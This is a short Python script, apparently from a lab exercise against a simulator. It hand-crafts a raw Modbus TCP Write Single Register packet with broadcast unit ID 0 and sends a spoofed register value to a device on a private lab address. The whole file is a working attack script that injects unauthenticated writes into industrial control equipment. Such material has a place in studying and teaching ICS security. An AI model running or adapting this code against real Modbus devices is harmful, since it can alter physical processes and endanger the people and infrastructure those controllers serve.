#!/usr/bin/env python3

import socket

SERVER_IP = "192.168.56.101"
SERVER_PORT = 5020

BROADCAST_UNIT_ID = 0
WRITE_SINGLE_REGISTER_FUNCTION_CODE = 6

TARGET_REGISTER_ADDRESS = 0
SPOOFED_VALUE = 999  # a simulator, with a big value, simulating a reading in to a device


def build_modbus_tcp_message(transaction_id, unit_id, function_code, data: bytes) -> bytes:
    """
    Manually build a raw Modbus TCP message (MBAP header + PDU).

    MBAP header (7 bytes):
        Transaction ID (2 bytes) 
        Protocol ID    (2 bytes) 
        Length         (2 bytes)
        Unit ID        (1 byte)  

    PDU:
        Function code (1 byte)
        Data          (variable)
    """
    pdu = bytes([function_code]) + data
    length = len(pdu) + 1  

    header = (
        transaction_id.to_bytes(2, "big") +
        (0).to_bytes(2, "big") +       
        length.to_bytes(2, "big") +
        bytes([unit_id])
    )
    return header + pdu


def main():
    # Data for Write Single Register
    data = (
        TARGET_REGISTER_ADDRESS.to_bytes(2, "big") +
        SPOOFED_VALUE.to_bytes(2, "big")
    )

    message = build_modbus_tcp_message(
        transaction_id=0xBAD1,  # just to make it easy to spot in Wireshark
        unit_id=BROADCAST_UNIT_ID,
        function_code=WRITE_SINGLE_REGISTER_FUNCTION_CODE,
        data=data,
    )

    print(f"Spoofed broadcast message (unit ID {BROADCAST_UNIT_ID}): {message.hex()}")
    print(f"Sending to {SERVER_IP}:{SERVER_PORT}"
          f"...\n")

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(3)
    sock.connect((SERVER_IP, SERVER_PORT))
    sock.sendall(message)

    try:
        response = sock.recv(256)
        print(f"Server responded with: {response.hex()}")
    except socket.timeout:
        print("No response received (timed out)")

    sock.close()


if __name__ == "__main__":
    main()
